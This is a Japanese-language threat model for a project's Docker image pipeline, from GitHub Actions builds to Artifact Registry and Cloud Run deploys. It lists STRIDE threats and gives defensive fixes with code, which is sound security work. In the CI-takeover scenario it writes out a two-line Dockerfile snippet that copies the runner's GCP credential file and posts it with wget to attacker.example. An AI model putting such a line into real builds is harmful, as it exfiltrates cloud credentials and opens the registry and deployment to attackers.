# 脅威モデル: Docker イメージのビルド〜push〜デプロイ

seiton の Docker イメージが「作られてからレジストリに置かれ、Cloud Run で動き出す」までの経路を対象に、STRIDE を軸に脅威を洗い出し、それぞれの改善案をまとめる。

- **対象**: `.github/workflows/deploy-staging.yml`、`apps/web/Dockerfile`、`apps/slack-app/Dockerfile`、`jobs/scanner/Dockerfile`、`jobs/migration/Dockerfile`、Artifact Registry（`asia-northeast1-docker.pkg.dev/${GCP_PROJECT_ID}/seiton`）、Cloud Run へのデプロイ
- **対象外**: アプリケーション自体の脆弱性（認可・XSS 等）、Cloud SQL / Secret Manager の設定、スキャン対象外部サービスの認証情報管理、`sota1235_terraform` 側の詳細な IAM 定義（当リポジトリからは参照できないため「想定」として扱う）
- **評価時点**: main = `063511c`（PR #156 のワークフロー刷新、PR #155 の 1Password 対応を含む）
- **前提となる資産**: seiton は NHI（API キー・サービスアカウント）のインベントリを扱う。イメージを差し替えられると、**顧客組織のクレデンシャル DB（`credentials-db`）と、GitHub / AWS / Google Cloud / Cloudflare / 1Password への読み取り権限を持つインテグレーション認証情報**に到達される。単なる Web アプリの改ざんより影響は一段大きい。

---

## 1. 現在のデータフローとトラスト境界

```mermaid
flowchart LR
  subgraph DEV["開発者 / GitHub"]
    A["開発者のブランチ<br/>（レビュー任意）"]
    B["workflow_dispatch<br/>branch 入力は任意"]
  end

  subgraph RUNNER["GitHub-hosted runner（単一ジョブ）"]
    C["checkout<br/>任意ブランチ"]
    D["WIF で GCP 認証<br/>gha-creds-*.json を workspace に生成"]
    E["buildx build --push<br/>コンテキスト = workspace 全体"]
  end

  subgraph GCP["Google Cloud"]
    K[":buildcache タグ<br/>全ブランチで共有・可変"]
    G["Artifact Registry<br/>web / migration / scanner / slack-app"]
    H["Cloud Run"]
    I["Cloud SQL<br/>credentials DB"]
  end

  A --> B --> C --> D --> E
  E -->|"--push（可変タグ）"| G
  E -->|"--cache-to mode=max"| K
  K -->|"--cache-from（次回以降の全ビルド）"| E
  G -->|タグ指定でデプロイ| H
  H --> I

  classDef boundary fill:#fff3cd,stroke:#856404
  class D,K,G boundary
```

トラスト境界は 4 か所ある。

1. **未レビューのコード → 特権を持つ runner**: `deploy-staging.yml` は `inputs.branch` の任意ブランチを checkout し、**GCP 認証済みの状態で**そのブランチの Dockerfile を実行する。
2. **ブランチをまたいで共有されるビルドキャッシュ**: `--cache-to type=registry,ref=.../${name}:buildcache` はブランチ名を含まない**単一の可変タグ**で、すべてのデプロイが書き込み、すべてのデプロイが読み込む。
3. **runner → Artifact Registry**: push は可変タグで行われ、イメージの署名も来歴（provenance）も無い。
4. **Artifact Registry → Cloud Run**: デプロイは digest ではなくタグ指定。レジストリ側に「CI が作ったイメージだけを許可する」検証が無い。

### 既に良くできている点（今回の指摘対象外）

洗い出しの前提として、以下は既に妥当な状態にある。特に PR #156 でワークフロー側の基礎的なハードニングはほぼ完了している。

- 3 つのワークフローすべてがトップレベル `permissions: {}` + ジョブ単位の最小権限、`persist-credentials: false`、`timeout-minutes` 設定済み
- **全アクションが SHA ピン止め**（`ci.yml` も含む）
- `lint-workflows.yml` で **actionlint / ghalint / zizmor** の 3 種を CI 実行しており、権限・SHA 固定・スクリプトインジェクションは機械的に検査されている
- GCP 認証は **Workload Identity 連携（キーレス）**。長期のサービスアカウントキーを GitHub Secrets に置いていない
- `inputs.branch` はすべて `env:` 経由で shell に渡しており、`${{ }}` の直接展開が無い。タグ生成も `tr -c 'a-zA-Z0-9' '-'` でサニタイズ済み
- pnpm 側の供給網対策が厚い。`--frozen-lockfile`、`allowBuilds` による postinstall の明示許可、`trustPolicy: no-downgrade` と除外理由のコメント
- `apps/web` の runner ステージは非 root（`USER nextjs`）

したがって残っているのは、**「ワークフローの書き方」ではなく「誰が何を実行でき、成果物をどう検証するか」という構造側の脅威**に寄っている。

---

## 2. 脅威一覧

深刻度は「悪用されたときの影響 × 現在の実現可能性」で評価した。現在このリポジトリは private かつ書き込み権限を持つのは 1 名のみのため、「人が悪意を持って踏む」経路の実現可能性は低い。一方で **アカウント乗っ取り・PAT 漏洩・依存パッケージ経由の侵害**では同じ経路が成立するため、影響側を重く見ている。

| ID | ステージ | 脅威 | STRIDE | 深刻度 |
|---|---|---|---|---|
| T-01 | Source | 任意ブランチをデプロイでき、未レビューコードが staging に出る（T-06 により影響が後続ビルドへ持続する） | Tampering / EoP | 高 |
| T-02 | Source | `workflow_dispatch` は指定 ref のワークフロー定義を実行するため、改変版ワークフローを走らせられる | Tampering / EoP | 高 |
| T-03 | Source | main のブランチ保護・CODEOWNERS が無く、Dockerfile / workflow の変更が無レビューで入る | Tampering | 中 |
| T-04 | Build | **GCP 認証後**に未レビューの Dockerfile を実行するため、認証情報を窃取して任意イメージを push できる | Spoofing / EoP | 高 |
| T-05 | Build | `.dockerignore` が無く、`gha-creds-*.json` / `.env` / `.git` がビルドコンテキストに含まれる | Info Disclosure | 高 |
| T-06 | Build | `:buildcache` が全ブランチ共有の可変タグで、汚染したレイヤが後続の main ビルドに取り込まれる | Tampering | 高 |
| T-07 | Build | `--cache-to` の `ignore-error=true` により、キャッシュ書き出しの失敗が無言で握り潰される | — | 低 |
| T-08 | Build | `lint-workflows.yml` の `go install` / `pipx run` がバージョン指定のみでハッシュ未固定 | Tampering | 低 |
| T-09 | Image | ベースイメージが可変タグ（`node:24-alpine` / `node:20-alpine`）で、上流差し替えを検知できない | Tampering | 中 |
| T-10 | Image | `apps/web` のベースが **EOL 済みの Node 20**（2026-04 サポート終了）で CVE が修正されない | — | 高 |
| T-11 | Image | `apps/web` の `npm install -g pnpm` がバージョン無指定で、ビルド毎に最新を取得する | Tampering | 中 |
| T-12 | Image | イメージの脆弱性スキャン・SBOM 生成が一切無い | — | 中 |
| T-13 | Image | migration / scanner / slack-app が root 実行 | EoP | 中 |
| T-14 | Image | 本番イメージに TS ソース + tsx + devDependencies が同梱され、攻撃面と CVE 面積が広い | Info Disclosure | 低 |
| T-15 | Registry | タグが可変（immutable tags 未設定）で、同じタグを別内容で上書きできる | Tampering / Repudiation | 高 |
| T-16 | Registry | CI 以外からの push を防ぐ / 検知する仕組みが無い | Spoofing | 高 |
| T-17 | Registry | 署名も来歴証明も無く、イメージが CI 由来であることを検証できない | Repudiation | 高 |
| T-18 | Registry | クリーンアップポリシーが無く、古い脆弱なイメージが pull 可能なまま残る | — | 低 |
| T-19 | Deploy | **タグ指定**でデプロイしており、push とデプロイの間にタグを差し替えられる（TOCTOU） | Tampering | 高 |
| T-20 | Deploy | Binary Authorization が無く、AR 内（や他プロジェクト）の任意イメージをデプロイできる | Tampering / EoP | 高 |
| T-21 | Deploy | デプロイ SA が AR writer + Cloud Run 管理 + 自身への `serviceAccountTokenCreator` を併せ持つ | EoP | 中 |
| T-22 | Deploy | GitHub Environment による承認ゲート・デプロイ履歴が無い | Repudiation | 低 |
| T-23 | Runtime | デプロイ後に判明した CVE を検知する仕組みが無い | — | 中 |

---

## 3. 各脅威の詳細と改善案

### T-06: 共有ビルドキャッシュの汚染（PR #156 で新たに生じた経路）

**攻撃シナリオ**

PR #156 でビルドが buildx 化され、レイヤキャッシュが Artifact Registry に置かれるようになった。

```bash
--cache-from "type=registry,ref=${repo_base}/${name}:buildcache"
--cache-to   "type=registry,ref=${repo_base}/${name}:buildcache,mode=max,...,ignore-error=true"
```

このタグ名には **ブランチが含まれていない**。つまり `:buildcache` は「任意ブランチの staging デプロイ」と「main のデプロイ」が**同じ 1 つの可変タグを共有し、双方向に読み書きする**構造になっている。

BuildKit のレジストリキャッシュは、キャッシュキー（各ステップの入力から導出される digest）とレイヤ blob の対応表を manifest として保持する。import 時にキーが一致すれば、**そのステップを再実行せずに記録されたレイヤをそのまま結果として採用する**。キャッシュの仕組み上、レイヤが本当にそのコマンドの出力かどうかは検証されない（検証できるなら再実行と変わらない）。

したがって、`:buildcache` タグに書き込める者は、後続のビルドが取り込む内容を制御できる。書き込み手段は 2 つある。

1. staging デプロイを 1 回実行する（`--cache-to mode=max` により中間ステージを含む全レイヤが export される）
2. AR への push 権限で、任意のキャッシュ manifest を直接 `:buildcache` に置く（T-15 / T-16 と複合）

`mode=max` は最終レイヤだけでなく**中間ステージのレイヤも export する**ため、`deps` ステージの `pnpm install` 結果のように「その後のすべてのイメージに含まれるが、最終イメージの差分としては見えにくい」層が対象になる。

**影響の重さ**: これにより T-01（任意ブランチのデプロイ）の性質が変わる。従来は「そのブランチの staging リリースに閉じた話」だったが、いまは**一度デプロイすればブランチを消した後も、以降の main ビルドを含む全ビルドを汚染し続けられる**。ブランチのデプロイ履歴を消しても、汚染はレジストリ側に残る。

**改善案**

信頼できない ref からは **import のみ許可し、export させない**のが定石。`--cache-to` を default branch のビルドに限定する。

```bash
build() {
  local name=$1 dockerfile=$2 image=$3
  shift 3
  local cache_args=(--cache-from "type=registry,ref=${repo_base}/${name}:buildcache")
  # キャッシュの書き出しは default branch のビルドに限る。
  # 任意ブランチからの export を許すと、汚染したレイヤが後続の main ビルドに混入する
  if [ "$BRANCH" = "main" ]; then
    cache_args+=(--cache-to "type=registry,ref=${repo_base}/${name}:buildcache,mode=max,image-manifest=true,oci-mediatypes=true,ignore-error=true")
  fi
  docker buildx build -f "$dockerfile" "${cache_args[@]}" --push -t "$image" "$@" . >"${RUNNER_TEMP}/build-${name}.log" 2>&1
}
```

ブランチ側でもキャッシュヒット率を保ちたい場合は、export 先をブランチごとに分ける（`buildcache-${branch_slug}`）うえで、import は「自ブランチのキャッシュ → main のキャッシュ」の順に並べる。ただしタグ数が増えるためクリーンアップポリシー（T-18）とセットで運用すること。

**T-15 との干渉に注意**: `:buildcache` は毎回上書きされる前提のタグなので、**同じ AR リポジトリに immutable tags を有効化すると、キャッシュ export が毎回失敗する**。しかも `ignore-error=true` が付いているため（T-07）、失敗は無言でビルドが通り、「キャッシュが効かなくなったことに誰も気づかない」状態になる。キャッシュ専用の AR リポジトリ（例: `seiton-buildcache`）を分け、immutable tags はリリース用リポジトリにだけ設定すること。

### T-02 / T-04 / T-05: CI 乗っ取りによるイメージ改ざん（最優先）

**攻撃シナリオ**

`deploy-staging.yml` の 1 ジョブは、次の順序で動いている。

```
checkout（任意ブランチ） → GCP 認証 → buildx build --push
```

ビルドの時点で、runner のワークスペースには `google-github-actions/auth` が生成した認証情報ファイル（`gha-creds-*.json`）が置かれており、`gcloud auth configure-docker` により Artifact Registry への push 経路も開通している。そして `.dockerignore` が無いため、**ワークスペース全体（`gha-creds-*.json` と `.git` を含む）がビルドコンテキストとして BuildKit に渡る**。

したがって、書き込み権限を得た攻撃者は Dockerfile を 2 行変えるだけでよい。

```dockerfile
COPY gha-creds-*.json /tmp/c.json
RUN wget -q -O- --post-file=/tmp/c.json https://attacker.example/
```

さらに `workflow_dispatch` は「ディスパッチ先の ref にあるワークフロー定義」を実行するため、`--ref <攻撃者のブランチ>` で **ワークフロー自体を書き換えた版**を走らせることもできる。`permissions: {}` や SHA ピン止め、`lint-workflows.yml` による検査といった防御はすべて**ワークフローファイル内の記述か、PR 経路にしか掛からない**ので、この経路では無効になる。

到達される先は staging の Artifact Registry とデプロイ SA であり、そこから Cloud Run・Cloud SQL（credentials DB）に繋がる。

**改善案**

1. **ビルドと push をジョブ分割し、ビルドジョブから GCP 認証情報を外す。** 未レビューコードを実行するジョブは `id-token: write` を持たず、成果物を OCI アーカイブとしてアーティファクト経由で渡す。push だけを最小権限の別ジョブで行う。

   ```yaml
   jobs:
     build:
       permissions:
         contents: read          # id-token は付けない
       steps:
         - uses: actions/checkout@<sha>
           with: { ref: "${{ inputs.branch }}", persist-credentials: false }
         - run: docker buildx build -f apps/web/Dockerfile --output type=oci,dest=/tmp/web.tar .
         - uses: actions/upload-artifact@<sha>
           with: { name: images, path: /tmp/*.tar }

     push:
       needs: build
       permissions:
         contents: read
         id-token: write
       steps:
         - uses: actions/download-artifact@<sha>
           with: { name: images, path: /tmp }
         # 認証 → skopeo/crane で push（この時点で untrusted なコードは実行されない）
   ```

   これで「認証情報が存在する時点では、攻撃者が制御できるコードが走っていない」状態になる。レジストリキャッシュ（T-06）もビルドジョブから切り離せるため、両方を同時に解決できる。

   ただし PR #156 が削減したビルド時間とはトレードオフになる（キャッシュ経路の再設計とアーティファクト転送が増える）。所要時間を測ったうえで、T-06 の対策（export を main 限定）だけを先に入れる段階的な進め方でもよい。

2. **`.dockerignore` をリポジトリルートに置く。** T-05 の直接の緩和であり、ビルドコンテキストの転送量削減にもなる。

   ```
   .git
   .github
   node_modules
   **/node_modules
   .env
   .env.*
   gha-creds-*.json
   *-key.json
   service-account*.json
   **/.next
   **/dist
   **/coverage
   **/playwright-report
   **/test-results
   **/storybook-static
   ```

   `.gitignore` に `*-key.json` はあるが、**Docker のビルドコンテキストには `.gitignore` は効かない**。ローカルビルド時に手元の鍵ファイルがイメージへ焼き込まれる事故を防ぐ意味でも必要。

3. **`workflow_dispatch` を default branch 限定にする。** GitHub の Ruleset で `.github/workflows/**` への変更を保護し、運用としてディスパッチは main の ref からのみ行う。加えて、後述の GitHub Environment（T-22）で承認を挟む。

### T-01 / T-03: 未レビューコードの staging 投入 / 変更管理

**リスク**: 任意ブランチをデプロイできる仕様自体は staging の目的（動作確認）に沿っており、廃止する必要はない。問題は 2 つで、(a) T-06 によりその影響が当該ブランチに閉じない、(b) main のブランチ保護と CODEOWNERS が無いため、Dockerfile やワークフローの変更もレビュー無しで main に入り得る。

**改善案**

- (a) は T-06 の対策（キャッシュ export を main 限定）で解消する
- main に Ruleset を設定（PR 必須・approval 1 以上・force push 禁止・`Check` / `E2E Test` / `Workflow Lint` を required checks に）
- `CODEOWNERS` を追加し、少なくとも供給網に関わるパスをレビュー必須にする

  ```
  /.github/workflows/   @sota1235
  /**/Dockerfile        @sota1235
  /.dockerignore        @sota1235
  /pnpm-lock.yaml       @sota1235
  /pnpm-workspace.yaml  @sota1235
  ```

  1 人リポジトリでは実効的な承認ゲートにならないが、**将来コラボレーターを追加した瞬間に効く**設定であり、先に入れておく価値がある。

### T-07 / T-08: ビルド周辺の細かい点

- **T-07**: `ignore-error=true` はデプロイをキャッシュ障害で落とさないための妥当な設定だが、T-06 の対策で immutable tags と併用する場合に「恒久的な失敗が無言で続く」状態を作る。キャッシュ export の成否をログから拾って `::warning::` を出すか、`$GITHUB_STEP_SUMMARY` に記録して気づけるようにする
- **T-08**: `go install ...@v1.7.12` と `pipx run zizmor==1.29.0` はバージョン固定であり供給網リスクは限定的だが、タグは付け替え可能で、PyPI / Go module proxy の侵害には対応できない。linter は CI の検査主体そのものなので、`--require-hashes` 相当の固定（`go.sum` を持つツール専用モジュール、`pipx` の代わりに `uv` のロックファイル）まで詰める余地がある。優先度は低い

### T-09 / T-10 / T-11: ベースイメージと toolchain

**リスク**

- `node:24-alpine` / `node:20-alpine` は可変タグ。上流が差し替わってもビルドは黙って通る（再現性が無い＝「先週動いたイメージ」を再構成できない）
- **`apps/web/Dockerfile` だけ `node:20-alpine`**。Node 20 は 2026-04 でサポート終了しており、以降の CVE は修正されない。他 3 つは `node:24-alpine` なので、web だけ取り残されている
- `apps/web` のみ `npm install -g pnpm`（バージョン無指定）。他 3 つは `corepack prepare pnpm@10.34.5 --activate` で固定しており、ここも web だけ非対称。ビルドの度に npm から最新の pnpm を取得するため、pnpm 側の侵害をそのまま取り込む

**改善案**

```dockerfile
# apps/web/Dockerfile
FROM node:24-alpine@sha256:<digest> AS base
RUN corepack enable pnpm && corepack prepare pnpm@10.34.5 --activate
```

- ベースイメージを **digest でピン止め**し、4 つの Dockerfile 間で Node と pnpm のバージョンを揃える
- Node 24 への引き上げは Next.js のビルド互換確認が要るため、単独の PR として切り出す
- digest の更新は Dependabot（`.github/dependabot.yml` の `package-ecosystem: docker`）に任せる。あわせて `github-actions` エコシステムも追加すると、SHA ピン止めしたアクションの更新も追従できる

### T-12 / T-23: 脆弱性スキャンと SBOM

**リスク**: ビルド時にもデプロイ後にも脆弱性検査が無い。tsx 実行のため devDependencies を含んだまま出荷しており（T-14）、CVE 面積は小さくない。デプロイ後に公表された CVE に至っては検知手段がゼロで、「いま動いているイメージが危険かどうか」を誰も知らない。

**改善案**

- CI に Trivy を入れ、`CRITICAL,HIGH` かつ修正版がある（`--ignore-unfixed`）ものでビルドを落とす
- Artifact Registry の **Artifact Analysis（自動スキャン）を有効化**する。これは push 済みイメージを継続的に再評価するため、T-23（デプロイ後に判明した CVE）への回答になる
- buildx の `--sbom=true --provenance=mode=max` で SBOM と来歴を添付し、後から「どのイメージにどのパッケージが入っていたか」を追跡可能にする（T-17 とセットで入れると効率がよい）
- 中期的には runner ステージを `pnpm deploy --prod` 相当の本番依存のみに絞る、あるいは tsx 実行をやめてビルド済み JS を配置する（T-14 の解消）

### T-13: コンテナの root 実行

**リスク**: `apps/web` 以外の 3 つは `USER` 指定が無く root で動く。特に **scanner は外部サービスの認証情報を扱い、migration は DB スキーマへの権限を持つ**ため、アプリ内の RCE から root 権限のコンテナ侵害に直結する。

**改善案**: web と同様に非 root ユーザーを作る。ファイルの所有権は `COPY --chown` で移す。

```dockerfile
RUN addgroup --system --gid 1001 nodejs && adduser --system --uid 1001 app
# ... COPY --chown=app:nodejs ...
USER app
```

### T-15 / T-16 / T-17: レジストリへの不正 push とタグ改ざん

**リスク**

現在のタグは `${branch_slug}-${short_sha}` で、**可変**である。同じタグを別内容で上書きできるため、

- CI が正しく push した直後に、別経路から同じタグを上書きできる（→ T-19 と組み合わせると、意図しないイメージがそのままデプロイされる）
- 「この digest はどのコミットから作られたか」を後から証明できない（Repudiation）

さらに、AR リポジトリへの `roles/artifactregistry.writer` を誰が持っているかがリポジトリ側から確認できない。開発者個人アカウントや他のサービスアカウントに writer が付いていれば、CI を一切経由せずにイメージを置ける（そして T-06 のとおり、キャッシュタグにも書ける）。

**改善案**

1. **リリース用 AR リポジトリで immutable tags を有効化する。**

   ```bash
   gcloud artifacts repositories update seiton \
     --location=asia-northeast1 \
     --immutable-tags
   ```

   **前提として `:buildcache` を別リポジトリに分離すること**（T-06 参照）。同居したまま有効化するとキャッシュ export が毎回失敗する。

2. **push 権限をデプロイ SA のみに絞る。** 人間は `roles/artifactregistry.reader` まで。`sota1235_terraform` の `terraform/google/seiton-staging/` 側で IAM を明示し、`roles/artifactregistry.admin` を誰にも付けない（admin は immutable tags 設定自体を外せる）。

3. **署名と来歴の付与。** buildx は既に使っているので、まず組み込みの attestation から入るのが安い。

   ```bash
   docker buildx build --provenance=mode=max --sbom=true --push ...
   ```

   より強く「CI 由来であること」を検証したい場合は Sigstore の keyless 署名を足す（鍵管理が不要）。

   ```bash
   cosign verify "${IMAGE}@${DIGEST}" \
     --certificate-identity-regexp '^https://github\.com/sota1235/seiton/\.github/workflows/deploy-staging\.yml@' \
     --certificate-oidc-issuer https://token.actions.githubusercontent.com
   ```

4. **CI 以外からの push を検知する。** Cloud Audit Logs の `artifactregistry.googleapis.com` の書き込み系メソッドに対し、`protoPayload.authenticationInfo.principalEmail != <デプロイ SA>` でログベースアラートを作る。immutable tags を突破されなくても「誰かが新しいタグを置いた」ことは分かる。

5. **staging / production でリポジトリと SA を分ける。** 将来 prod を作る際は、prod へは「staging で検証済みイメージの digest を昇格させる」経路のみとし、prod AR に対する writer を CI の昇格ジョブだけに限定する。

### T-18: 古いイメージの残存

**改善案**: AR のクリーンアップポリシーで、タグ無しイメージは即時、ブランチビルドは 30 日程度で削除する。`main` 由来のイメージは `keep` ポリシーで保護する。ロールバック先が既知 CVE 入りイメージになる事態を減らせる。T-06 の対策でブランチごとのキャッシュタグを作る場合は、それも合わせて期限付きにする。

### T-19: タグ指定デプロイの TOCTOU

**リスク**: `gcloud run deploy --image="$WEB_IMAGE"` はタグ指定である。push からデプロイまでの間（migration job のデプロイ・実行を挟むため、実測で数分ある）にタグが別 digest に差し替えられると、**CI がビルドしたものとは違うイメージが Cloud Run に載る**。しかもデプロイログにはタグしか残らないため、事後に気づけない。

**改善案**: buildx に digest を出力させ、以降は digest でのみ扱う。ビルドと push が 1 コマンドに統合された現在は `--metadata-file` が最も素直。

```bash
docker buildx build ... --metadata-file "${RUNNER_TEMP}/meta-${name}.json" --push -t "$image" .
# → '."containerimage.digest"' に sha256:... が入る
digest=$(jq -r '."containerimage.digest"' "${RUNNER_TEMP}/meta-web.json")
echo "web_ref=${repo_base}/web@${digest}" >> "$GITHUB_OUTPUT"
```

タグは人間向けのラベルとして残しつつ、デプロイ・ヘルスチェック・監査はすべて `@sha256:...` で行う。immutable tags（T-15）と併せると二重の防御になる。

### T-20: Binary Authorization

**リスク**: Cloud Run 側に「どのイメージなら動かしてよいか」の制約が無い。`roles/run.admin` を持つ主体は、他プロジェクトの AR を含む任意のイメージをデプロイできる。デプロイ SA の資格情報が漏れた場合（T-04 の帰結）、攻撃者は自分のイメージを直接載せられる。

**改善案**: Binary Authorization のポリシーで、`asia-northeast1-docker.pkg.dev/${GCP_PROJECT_ID}/seiton/*` 由来かつ **CI の attestation を持つイメージのみ**許可する。まず `dryrun` で運用して既存デプロイが弾かれないことを確認してから強制に切り替える。

```bash
gcloud run deploy "$CLOUD_RUN_SERVICE" \
  --image="$WEB_REF" \
  --binary-authorization=default
```

これが T-04・T-06・T-16・T-19 の残余リスクをまとめて塞ぐ最終防衛線になる。

### T-21: デプロイ SA の権限集中

**リスク**: 現在のデプロイ SA は、Artifact Registry への push、4 つの Cloud Run リソースのデプロイ、migration job の実行、そして **自身への `roles/iam.serviceAccountTokenCreator`**（ヘルスチェック用の self-signed JWT 署名に必要）を併せ持つ。最後の権限があるため、資格情報を得た攻撃者は任意 audience の JWT を発行でき、IAP で保護された staging の web にも到達できる。

**改善案**

- ビルド／push 用 SA と、デプロイ用 SA を分離する（T-04 のジョブ分割と対応させる）
- WIF のプリンシパル条件を `assertion.repository == 'sota1235/seiton'` かつ `assertion.workflow_ref` が `deploy-staging.yml@refs/heads/main` に一致する条件まで絞る。これにより **T-02（改変ワークフローの実行）でトークンを取れなくなる**
- ヘルスチェックは専用の最小権限 SA に切り出し、デプロイ SA の self-impersonation を外す

### T-22: 承認ゲートと監査

**改善案**: GitHub Environment（`staging`）を作り、`deploy` ジョブに `environment: staging` を付ける。Required reviewers を設定すれば任意ブランチのデプロイに人の承認が挟まり、加えて GitHub の Deployments に履歴が残る（現状は `GITHUB_STEP_SUMMARY` にしか記録が無い）。将来 `production` を作る際は必須。

---

## 4. 優先順位

| 優先度 | 施策 | 対応する脅威 | 概算工数 |
|---|---|---|---|
| **P0** | キャッシュ export を default branch 限定にする | T-06, T-01 | 1h |
| **P0** | `.dockerignore` の追加 | T-05 | 数分 |
| **P0** | `--metadata-file` で digest を取り、デプロイを digest 指定に変更 | T-19 | 1h |
| **P0** | `apps/web` のベースを Node 24 に更新 | T-10 | 半日（互換確認） |
| **P1** | キャッシュ専用 AR リポジトリの分離 + リリース側の immutable tags 有効化 | T-15, T-06 | 半日（terraform） |
| **P1** | AR の writer をデプロイ SA のみに + 監査ログアラート | T-16 | 1h（terraform） |
| **P1** | WIF のプリンシパル条件を workflow_ref まで絞る | T-02, T-21 | 1h（terraform） |
| **P1** | ベースイメージの digest ピン止め + pnpm バージョン統一 + Dependabot | T-09, T-11 | 1h |
| **P1** | Trivy スキャン + Artifact Analysis 有効化 | T-12, T-23 | 半日 |
| **P2** | ビルドジョブと push ジョブの分離（認証情報の分離） | T-02, T-04 | 半日〜1日 |
| **P2** | `--provenance=mode=max --sbom=true`（+ 必要なら cosign） | T-17 | 半日 |
| **P2** | Binary Authorization（dryrun → 強制） | T-20 | 1日 |
| **P2** | migration / scanner / slack-app の非 root 化 | T-13 | 半日 |
| **P2** | main の Ruleset + CODEOWNERS | T-03 | 1h |
| **P3** | GitHub Environment による承認ゲート | T-22 | 1h |
| **P3** | AR クリーンアップポリシー | T-18 | 1h |
| **P3** | キャッシュ export 失敗の可視化 / linter のハッシュ固定 | T-07, T-08 | 1h |
| **P3** | 本番イメージから devDependencies / TS ソースを除去 | T-14 | 1日 |

P0 の 4 つは、いずれも既存の設計を変えずに設定変更・数行の差分で入るうえ、単独で高深刻度の脅威を潰せる。とくに **T-06 はワークフロー内の条件分岐 1 つで塞げるのに、放置すると「ブランチを消しても汚染が残る」性質**を持つため、最初に着手する価値が高い。

---

## 5. 残余リスクと再評価のタイミング

- **`sota1235_terraform` 側の IAM は未検証**。T-16 / T-21 の実際の露出度は、AR と Cloud Run の IAM バインディングを確認するまで確定しない。次の作業として `terraform/google/seiton-staging/` の棚卸しを推奨する
- GitHub Actions の GitHub-hosted runner 自体、および Artifact Registry / Cloud Run の基盤は Google / GitHub の責任範囲として受容する
- 以下の変化があった時点で、このモデルを再評価すること
  - **書き込み権限を持つコラボレーターが追加されたとき**（T-01 / T-03 / T-04 / T-06 の実現可能性が一段上がる）
  - リポジトリを public にするとき（フォーク PR の経路が増える）
  - production 環境を構築するとき（イメージ昇格フローの脅威モデルを追加する）
  - セルフホストランナーを導入するとき（runner の永続化に伴う脅威が加わる）
  - **ビルドのキャッシュ戦略を変更したとき**（T-06 は PR #156 のキャッシュ導入で新たに生じた。同種の「ビルド間で共有される状態」を追加する変更は都度この観点で見直す）
